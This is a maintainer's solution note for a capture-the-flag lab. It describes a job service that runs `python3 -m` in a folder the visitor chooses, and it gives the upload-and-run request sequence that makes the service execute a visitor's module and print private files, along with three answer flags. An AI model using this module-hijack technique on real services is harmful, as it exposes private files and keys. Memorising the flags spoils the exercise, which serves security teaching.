# Maintainer notes

## Solution

PUT `report.py` to `/files/report.py` with `print(open('/srv/private/note').read())`, then `POST /jobs?module=report&cwd=/srv/share` and `POST /run/N`. Repeat with the key in a second job.

-   `service-docs`: `HACKIN{16439c43e06b84d291603c05069b6c27}`
-   `private-note`: `HACKIN{f17cffd3bfffb4898237b28c5d3ed27b}`
-   `private-key`: `HACKIN{96985466442f66d17474f3c851ee1c4d}`

## Security note

The job service runs `python3 -m` in a folder that the job names. Python puts the current folder first, so a visitor's module replaces the report. The weakness is deliberate, in a made-up service of this lab, and it teaches the reasoning. The service has its own account and keeps its private files for itself. Names and flags are made up. The lab has no route outside, and no kernel or Docker weakness is used. The lab does not need root.
